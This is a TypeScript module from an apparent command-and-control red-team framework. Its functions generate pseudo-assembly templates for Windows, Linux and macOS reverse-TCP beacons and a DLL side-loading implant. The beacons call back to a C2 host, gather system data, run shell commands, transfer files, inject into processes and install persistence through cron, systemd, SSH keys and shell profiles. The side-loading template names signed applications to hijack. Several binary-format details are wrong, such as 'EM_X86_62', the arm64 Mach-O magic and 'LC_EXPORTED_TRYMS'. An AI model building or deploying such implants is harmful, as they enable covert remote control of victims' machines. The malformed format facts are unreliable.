// ============================================================================
// C2 Framework Lite - Executable Payload Generators
// For Authorized Security Testing Only
// ============================================================================

import type { PayloadConfig, GeneratedPayload, EvasionTechnique } from '../types.js';
import { base64Encode, hexEncode, generateUuid } from '../utils/encoding.js';
import { sha256Hash } from '../utils/crypto.js';

/**
 * Executable payload options
 */
interface ExePayloadOptions {
  type: 'windows-exe' | 'linux-elf' | 'macos-dylib' | 'dll-sideloading';
  architecture: 'x86' | 'x64' | 'arm64';
  listenerUrl: string;
  evasionTechniques: EvasionTechnique[];
  outputFormat: 'raw' | 'base64' | 'hex';
  staged: boolean;
}

/**
 * Generate simulated Windows executable payload information
 */
async function generateWindowsExe(options: ExePayloadOptions): Promise<string> {
  // This generates a SIMULATED executable template/info
  // Real executables would be compiled from source or generated via a compiler
  
  const archFlag = options.architecture === 'x86' ? '-m32' : '-m64';
  const listenerParts = options.listenerUrl.split(':');
  const host = listenerParts[0];
  const port = listenerParts[1] || '443';

  // Simulated PE header structure (for educational purposes)
  const peTemplate = `
; ============================================================================
; Simulated PE Executable Template - EDUCATIONAL PURPOSE ONLY
; Architecture: ${options.architecture}
; Type: Reverse TCP
; Listener: ${host}:${port}
; ============================================================================

; PE Header Information:
;   Signature: MZ\\x90\\x00
;   Machine: ${options.architecture === 'x64' ? '0x8664 (AMD64)' : '0x14c (i386)'}
;   Subsystem: WINDOWS_GUI (or CONSOLE)
;   
; Sections:
;   .text  - Code section (contains payload)
;   .data  - Data section (strings, configuration)
;   .rdata - Read-only data (imports, resources)
;   .reloc - Relocation table

; Entry Point: _start -> main -> beacon_thread

; === Configuration Block ===
CONFIG_BLOCK:
    db "${host}", 0x00           ; C2 Host (null terminated)
    dw ${port}                    ; C2 Port
    dd 60000                      ; Sleep interval (ms)
    db 25                         ; Jitter percentage
    
; === Import Table (simulated) ===
IMPORTS:
    ; kernel32.dll
        VirtualAlloc
        VirtualProtect
        CreateThread
        WaitForSingleObject
        LoadLibraryA
        GetProcAddress
        CreateToolhelp32Snapshot
        Process32First
        Process32Next
    ; ws2_32.dll
        WSAStartup
        WSASocketA
        connect
        send
        recv
        inet_addr
        htons
    ; advapi32.dll
        OpenProcessToken
        LookupPrivilegeValueA
        AdjustTokenPrivileges

; === Code Section ===
_start:
    call get_base_address
    call resolve_imports
    call init_networking
    spawn beacon_main as thread
    enter message loop (if GUI)
    or infinite loop (if console)

beacon_main:
    loop:
        connect_to_c2(CONFIG_BLOCK.host, CONFIG_BLOCK.port)
        if connected:
            send_beacon_metadata()
            while connected:
                receive_task()
                execute_task(task)
                send_task_result()
                sleep_with_jitter(CONFIG_BLOCK.sleep, CONFIG_BLOCK.jitter)
        else:
            exponential_backoff()
        goto loop

; === Functions ===
connect_to_c2:
    socket(af_inet, sock_stream, ipproto_tcp)
    sockaddr_in(sin_family=AF_INET, sin_port=htons(port), sin_addr=inet_addr(host))
    connect(socket, sockaddr, sizeof(sockaddr))
    return socket

send_beacon_metadata:
    gather_system_info(pid, username, hostname, os_version, arch, integrity_level)
    encrypt_and_send(metadata_packet)
    
receive_task:
    recv(socket, buffer, size, 0)
    decrypt(buffer)
    validate_checksum(buffer)
    return task_struct

execute_task:
    switch task.type:
        TASK_SHELL:     popen(cmd, read_pipe)
        TASK_UPLOAD:     write_file(path, data)
        TASK_DOWNLOAD:   read_file(path), send_data
        TASK_SCREENSHOT: capture_screen(), compress(), send_data
        TASK_MIGRATE:    inject_into_process(target_pid)
        TASK_PERSIST:    install_persistence(method)
        default:         unknown_task_response()

sleep_with_jitter(base_ms, jitter_pct):
    actual_sleep = base_ms + random(-jitter_pct, +jitter_pct) * base_ms / 100
    split_sleep(actual_sleep)  ; Anti-analysis technique
`;

  return peTemplate.trim();
}

/**
 * Generate simulated Linux ELF binary template
 */
async function generateLinuxElf(options: ExePayloadOptions): Promise<string> {
  const listenerParts = options.listenerUrl.split(':');
  const host = listenerParts[0];
  const port = listenerParts[1] || '8080';

  const elfTemplate = `
; ============================================================================
; Simulated ELF Binary Template - EDUCATIONAL PURPOSE ONLY
; Architecture: ${options.architecture}
; Type: Linux Reverse Shell / Beacon
; Listener: ${host}:${port}
; ============================================================================

; ELF Header:
;   e_ident: \\x7fELF
;     e_class: ${options.architecture === 'x64' ? 'ELFCLASS64 (2)' : 'ELFCLASS32 (1)'}
;     e_data: ELFDATA2LSB (1) - Little Endian
;     e_version: EV_CURRENT (1)
;     e_osabi: ELFOSABI_NONE (0)
;   e_type: ET_EXEC (2) - Executable file
;   e_machine: ${options.architecture === 'x64' ? 'EM_X86_62 (62)' : options.architecture === 'arm64' ? 'EM_AARCH64 (183)' : 'EM_386 (3)'}
;   e_entry: _start address

; Program Headers:
;   PT_LOAD (1) - Code segment (R-X)
;   PT_LOAD (1) - Data segment (RW-)
;   PT_GNU_STACK (0x6474e551) - Stack permissions

; Sections:
;   .text   - Executable code
;   .rodata - Read-only data (strings)
;   .data   - Initialized data
;   .bss    - Uninitialized data
;   .got.plt - Global offset table
;   .plt    - Procedure linkage table
;   .dynamic - Dynamic linking info
;   .dynsym - Dynamic symbol table
;   .dynstr - Dynamic string table

; === Configuration ===
.section .rodata
c2_host:    .asciz "${host}"
c2_port:    .word ${port}
sleep_time: .quad 60000
jitter:     .byte 25

.section .text
.globl _start
.type _start, @function

_start:
    ; Set up stack
    xor ebp, ebp
    mov esp, 0x0
    
    ; Initialize libc
    call __libc_start_main@plt
    ; Arguments: main, argc, argv, init, fini, rtld_fini
    
main:
    ; Daemonize (optional)
    ; fork(), setsid(), fork()
    
    ; Signal handling
    signal(SIGPIPE, SIG_IGN)
    signal(SIGCHLD, SIG_IGN)
    
    ; Enter beacon loop
    jmp beacon_loop

beacon_loop:
    ; Connect to C2
    push domain (AF_INET)
    push type (SOCK_STREAM)
    push protocol (IPPROTO_TCP)
    call socket@plt
    
    ; Setup sockaddr_in
    ; sin_family = AF_INET
    ; sin_port = htons(c2_port)
    ; sin_addr.s_addr = inet_addr(c2_host)
    
    call connect@plt
    test eax, eax
    jz connected
    
    ; Backoff on failure
    call sleep_exponential
    jmp beacon_loop

connected:
    ; Send metadata
    call gather_metadata
    call send_packet
    
command_loop:
    ; Receive task
    call recv_packet
    test eax, eax
    jle reconnect
    
    ; Parse and execute
    call parse_command
    call execute_command
    call send_result
    
    ; Sleep with jitter
    call calculate_jittered_sleep
    call sleep_interruptible
    jmp command_loop

reconnect:
    close(sockfd)
    call sleep_backoff
    jmp beacon_loop

gather_metadata:
    ; Collect system information
    ; - PID (getpid)
    ; - UID/GID (getuid/getgid)
    ; - Hostname (gethostname)
    ; - Username (getlogin_r)
    ; - OS info (/proc/version)
    ; - Process name (readlink /proc/self/exe)
    ; - Network interfaces (ioctl SIOCGIFCONF)
    ret

execute_command:
    ; Command dispatch table
    cmp cmd_type, CMD_SHELL
    je do_shell
    cmp cmd_type, CMD_DOWNLOAD
    je do_download
    cmp cmd_type, CMD_UPLOAD
    je do_upload
    cmp cmd_type, CMD_SCREENSHOT
    je do_screenshot
    cmp cmd_type, CMD_PERSIST
    je do_persist
    cmp cmd_type, CMD_MIGRATE
    je do_migrate
    jmp do_unknown

do_shell:
    ; Execute shell command
    ; fork() -> execve("/bin/sh", ["sh", "-c", cmd], envp)
    ; Capture stdout/stderr
    ; Return output to C2
    ret

do_persist:
    ; Install persistence methods
    ; - Cron job addition
    ; - systemd service creation
    ; - SSH authorized_keys
    ; - Init script modification
    ; - Profile modification (.bashrc, .profile)
    ret
`;

  return elfTemplate.trim();
}

/**
 * Generate simulated macOS dylib template
 */
async function generateMacosDylib(options: ExePayloadOptions): Promise<string> {
  const listenerParts = options.listenerUrl.split(':');
  const host = listenerParts[0];
  const port = listenerParts[1] || '443';

  return `
; ============================================================================
; Simulated Mach-O Dylib Template - EDUCATIONAL PURPOSE ONLY
; Platform: macOS / Darwin
; Architecture: ${options.architecture}
; Type: Dynamic Library (Dylib)
; Listener: ${host}:${port}
; ============================================================================

; Mach-O Header:
;   magic: ${options.architecture === 'arm64' ? '0x64000000 (MH_MAGIC_64)' : '0xFEEDFACF (MH_MAGIC_64)'}
;   cputype: ${options.architecture === 'arm64' ? 'CPU_TYPE_ARM (12)' : 'CPU_TYPE_X86_64 (0x01000007)'}
;   cpusubtype: CPU_SUBTYPE_ALL
;   filetype: MH_DYLIB (6)
;   ncmds: number of load commands
;   sizeofcmds: total size of load commands
;   flags: MH_DYLDLINK | MH_NOUNDEFS | MH_PIE

; Load Commands:
;   LC_SEGMENT_64 (__TEXT)       - Code segment
;   LC_SEGMENT_64 (__DATA)       - Data segment
;   LC_SEGMENT_64 (__DATA_CONST) - Const data
;   LC_DYLD_INFO                 - Lazy binding info
;   LC_SYMTAB                    - Symbol table
;   LC_DYSYMTAB                  - Dynamic symbol table
;   LC_LOAD_DYLIB                - Linked libraries
;   LC_UUID                      - Module UUID
;   LC_VERSION_MIN_MACOSX        - Minimum OS version
;   LC_SOURCE_VERSION            - Source version
;   LC_EXPORTED_TRYMS            - Exported symbols
;   LC_FUNCTION_STARTS           - Function start addresses
;   LC_CODE_SIGNATURE            - Code signature slot

; Imports:
;   libSystem.B.dylib
;     - _malloc, _free, _memcpy, _memset
;     - _socket, _connect, _send, _recv
;     - _fork, _execv, _popen
;     - _dlopen, _dlsym
;     - _pthread_create, _pthread_mutex_lock/unlock
;     - _CFStringCreateWithCString
;     - _objc_msgSend (if Objective-C)

; Configuration:
c2_host:    .asciz "${host}"
c2_port:    .quad ${port}
sleep_interval: .quad 30000
jitter:     .byte 20

; Exported functions (for loading):
; _initialize_beacon  - Main entry point called after injection
; _cleanup            - Cleanup before unload
; _heartbeat          - Manual heartbeat trigger

.text
.globl _initialize_beacon
_initialize_beacon:
    ; Save registers
    push rbp
    mov rbp, rsp
    
    ; Check if already running
    ; (prevent double injection)
    call check_singleton
    test rax, rax
    jnz .already_running
    
    ; Initialize
    call setup_signal_handlers
    call create_worker_thread
    xor rax, rax
    pop rbp
    ret

.already_running:
    mov rax, -1
    pop rbp
    ret

check_singleton:
    ; Check for existing instance
    ; Using shared memory or file lock
    ret

create_worker_thread:
    ; Spawn beacon thread
    ; pthread_create(&thread, NULL, beacon_main, NULL)
    ret

beacon_main:
    ; Main beacon loop (similar to Linux version)
    ; but with macOS-specific adaptations
    
.loop:
    call connect_c2
    test rax, rax
    jz .connected
    
    ; macOS-specific backoff
    call sleep_macos_backoff
    jmp .loop

.connected:
    call send_metadata_macos
    jmp .command_loop

.command_loop:
    call recv_encrypted_task
    call decrypt_task
    call execute_task
    call encrypt_result
    call send_result
    call sleep_with_jitter
    jmp .command_loop

send_metadata_macos:
    ; Gather macOS-specific info
    ; - sw_vers (product version)
    ; - sysctl hw.model, kern.osversion
    ; - ioreg -l (hardware details)
    ; - scutil --get ComputerName
    ; - whoami, hostname
    ; - launchctl list (services)
    ret
`.trim();
}

/**
 * Generate DLL sideloading payload template
 */
async function generateDllSideloading(options: ExePayloadOptions): Promise<string> {
  return `
; ============================================================================
; Simulated DLL Side-Loading Template - EDUCATIONAL PURPOSE ONLY
; Technique: T1574.002 - Hijack Execution Flow: DLL Side-Loading
; ============================================================================

; Common target applications for side-loading:
; - Microsoft Office components (version.dll, urlmon.dll)
; - Adobe Reader (icute.dll, bib.dll)
; - TeamViewer (tv_w32.dll)
; - Steam (steamui.dll)
; - Various other signed binaries

; Export table must match original DLL exports
; to avoid errors when loaded by legitimate application

; === DLL Entry Point ===
DllMain(hinstDLL, fdwReason, lpvReserved):
    switch fdwReason:
        case DLL_PROCESS_ATTACH:
            ; Disable thread attach notifications
            DisableThreadLibraryCalls(hinstDLL)
            
            ; Create worker thread for payload
            ; (don't block DllMain!)
            CreateThread(NULL, 0, payload_thread, NULL, 0, NULL)
            return TRUE
            
        case DLL_PROCESS_DETACH:
            cleanup()
            return TRUE
            
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
            return TRUE

payload_thread(param):
    ; Wait for host application to initialize
    Sleep(5000)  ; 5 second delay
    
    ; Verify we're in target process
    if not is_target_process():
        exit_cleanly()
    
    ; Execute payload
    call beacon_init
    call beacon_main_loop
    return 0

is_target_process:
    ; Check parent process or specific conditions
    ; Return true if safe to execute
    return true/false

; === Required Exports (example for version.dll) ===
; These exports vary based on which DLL you're impersonating

export GetFileVersionInfoA:
    ; Forward to original or stub
    return ERROR_CALL_NOT_IMPLEMENTED

export GetFileVersionInfoByIndex:
    return ERROR_CALL_NOT_IMPLEMENTED

export GetFileVersionInfoSizeA:
    return 0

export GetFileVersionInfoSizeW:
    return 0

export GetFileVersionInfoW:
    return FALSE

export VerFindFileA:
    return 0

export VerFindFileW:
    return 0

export VerInstallFileA:
    return 0

export VerInstallFileW:
    return 0

export VerLanguageNameA:
    return 0

export VerLanguageNameW:
    return 0

export VerQueryValueA:
    return FALSE

export VerQueryValueW:
    return FALSE

; === Optional: Proxy original DLL ===
; Load original DLL from different location
; Forward all exports to original implementation
; This maintains functionality of host application

load_original_dll():
    ; Construct path to original DLL
    ; e.g., C:\\original\\dlls\\version.dll
    original_path = get_original_dll_path()
    hOriginal = LoadLibrary(original_path)
    return hOriginal

proxy_export(export_name, args):
    ; Look up export in original DLL
    proc = GetProcAddress(hOriginal, export_name)
    ; Call original implementation
    return proc(args)
`.trim();
}

/**
 * Generate executable payload
 */
export async function generateExecutablePayload(config: PayloadConfig): Promise<GeneratedPayload> {
  const options: ExePayloadOptions = {
    type: config.type as ExePayloadOptions['type'],
    architecture: config.architecture || 'x64',
    listenerUrl: config.listenerUrl || 'http://10.0.0.5:8080',
    evasionTechniques: config.evasionTechniques || [],
    outputFormat: (config.outputFormat || 'base64') as ExePayloadOptions['outputFormat'],
    staged: config.staged
  };

  let rawPayload: string;

  switch (options.type) {
    case 'windows-exe':
      rawPayload = await generateWindowsExe(options);
      break;
    case 'linux-elf':
      rawPayload = await generateLinuxElf(options);
      break;
    case 'macos-dylib':
      rawPayload = await generateMacosDylib(options);
      break;
    case 'dll-sideloading':
      rawPayload = await generateDllSideloading(options);
      break;
    default:
      rawPayload = await generateWindowsExe(options);
  }

  // Apply encoding
  let encodedPayload: string;
  let commandToExecute: string;

  switch (options.outputFormat) {
    case 'hex':
      encodedPayload = hexEncode(rawPayload);
      commandToExecute = `# Hex-encoded payload - decode and compile`;
      break;
    case 'base64':
    default:
      encodedPayload = base64Encode(rawPayload);
      commandToExecute = `# Base64-encoded payload template`;
      break;
  }

  const checksum = await sha256Hash(encodedPayload);

  // MITRE techniques
  const mitreTechniques: string[] = [];
  if (options.type === 'windows-exe') mitreTechniques.push('T1204.002'); // User Execution: Malicious File
  if (options.type === 'linux-elf') mitreTechniques.push('T1204.002');
  if (options.type === 'dll-sideloading') mitreTechniques.push('T1574.002');
  if (options.type === 'macos-dylib') mitreTechniques.push('T1574.001');
  if (options.evasionTechniques.length > 0) mitreTechniques.push('T1027');

  return {
    payloadId: `${options.type.substring(0, 3)}-${generateUuid().substring(0, 8)}`,
    type: options.type,
    platform: config.platform || (options.type === 'linux-elf' ? 'linux' : options.type === 'macos-dylib' ? 'macos' : 'windows'),
    architecture: options.architecture,
    listener: options.listenerUrl,
    outputFormat: options.outputFormat,
    payload: encodedPayload,
    commandToExecute,
    mitreTechniques: [...new Set(mitreTechniques)],
    indicators: [
      `${options.type.toUpperCase()} payload`,
      'Network connection to C2 server',
      options.evasionTechniques.includes('process-hollowing') ? 'Process hollowing indicators' : '',
      options.evasionTechniques.includes('process-injection') ? 'Memory injection indicators' : ''
    ].filter(Boolean),
    warnings: [
      '⚠️ AUTHORIZED USE ONLY',
      'Simulated payload template (not functional executable)',
      'Compile with appropriate toolchain for target platform',
      'Test in isolated environment only'
    ],
    size: new Blob([encodedPayload]).size,
    checksum
  };
}

/**
 * Get executable payload templates
 */
export function getExeTemplates(): Array<{
  id: string;
  name: string;
  type: string;
  platforms: string[];
  architectures: string[];
  description: string;
  mitreTechniques: string[];
}> {
  return [
    {
      id: 'exe-windows-x64',
      name: 'Windows x64 Executable',
      type: 'windows-exe',
      platforms: ['windows'],
      architectures: ['x64'],
      description: 'Standard Windows PE executable with reverse TCP beacon',
      mitreTechniques: ['T1204.002', 'T1059.001']
    },
    {
      id: 'exe-windows-x86',
      name: 'Windows x86 Executable',
      type: 'windows-exe',
      platforms: ['windows'],
      architectures: ['x86'],
      description: '32-bit Windows PE for legacy system compatibility',
      mitreTechniques: ['T1204.002', 'T1059.001']
    },
    {
      id: 'exe-linux-x64',
      name: 'Linux x64 ELF',
      type: 'linux-elf',
      platforms: ['linux'],
      architectures: ['x64'],
      description: 'Linux ELF binary with beacon capabilities',
      mitreTechniques: ['T1204.002', 'T1059.004']
    },
    {
      id: 'exe-linux-arm64',
      name: 'Linux ARM64 ELF',
      type: 'linux-elf',
      platforms: ['linux'],
      architectures: ['arm64'],
      description: 'ARM64 Linux binary for embedded/IoT devices',
      mitreTechniques: ['T1204.002', 'T1059.004']
    },
    {
      id: 'exe-macos-arm64',
      name: 'macOS ARM64 Dylib',
      type: 'macos-dylib',
      platforms: ['macos'],
      architectures: ['arm64'],
      description: 'macOS dynamic library for Apple Silicon',
      mitreTechniques: ['T1574.001', 'T1059.006']
    },
    {
      id: 'exe-dll-side-load',
      name: 'DLL Side-Loading',
      type: 'dll-sideloading',
      platforms: ['windows'],
      architectures: ['x64', 'x86'],
      description: 'DLL for side-loading into signed processes',
      mitreTechniques: ['T1574.002', 'T1059.001']
    }
  ];
}
